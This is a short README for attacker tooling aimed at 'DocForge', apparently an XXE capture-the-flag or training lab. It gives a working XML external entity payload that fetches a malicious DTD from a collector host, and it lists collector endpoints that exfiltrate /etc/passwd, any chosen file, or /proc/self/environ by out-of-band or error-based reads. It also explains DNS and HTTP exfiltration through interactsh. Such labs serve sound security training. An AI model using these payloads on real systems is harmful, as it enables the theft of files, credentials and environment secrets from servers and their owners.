# Attacker tooling — DocForge XXE

Out-of-band XXE needs a server you control that (a) serves the malicious DTD the
target fetches, and (b) receives the callbacks that carry stolen data. Two options:

## Option 1 — the bundled collector (isolated network)

```bash
python3 collector.py --host <ADDR_THE_TARGET_CAN_REACH_YOU_ON> --port 9095
# same machine as the lab?  use:  --host host.docker.internal
```

It serves ready-made DTDs and prints decoded callbacks:

| URL | Technique |
|-----|-----------|
| `/dtd/passwd`         | OOB base64 exfil of `/etc/passwd` → `/leak` |
| `/dtd/read?file=PATH` | OOB base64 exfil of any file → `/leak` |
| `/dtd/environ`        | error-based read of `/proc/self/environ` (base64) |
| `/dtd/flag?path=PATH` | error-based read of a file (multi-line) |

Send DocForge a document that pulls your DTD:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % dtd SYSTEM "http://host.docker.internal:9095/dtd/passwd"> %dtd; ]>
<r>x</r>
```

- `/dtd/passwd` and `/dtd/read` print the exfiltrated file in the collector console.
- `/dtd/environ` and `/dtd/flag` are **error-based**: the data comes back in
  DocForge's own HTTP response, inside the `warnings` array (the text after
  `nonexistent/`). For `environ`, base64-decode that string.

## Option 2 — interactsh (real-world / DNS channel)

```bash
interactsh-client            # prints your unique oast domain, e.g. abc.oast.pro
```

Host `dtd/passwd-oob.dtd` (edit `ATTACKER` → your interactsh host) on any web
server you control, then exfil over HTTP or DNS to the oast domain. interactsh
logs both DNS lookups and full HTTP requests, so the base64 blob in the query
string is captured there. DNS-only channel: put the (short, base64, label-safe)
data in a subdomain of your oast domain.

## The three static DTD templates

`dtd/passwd-oob.dtd`, `dtd/environ-error.dtd`, `dtd/flag-error.dtd` — edit the
`ATTACKER` / `FLAG_PATH` placeholders and host them yourself if you are not using
the collector.

> Authorised training use only.
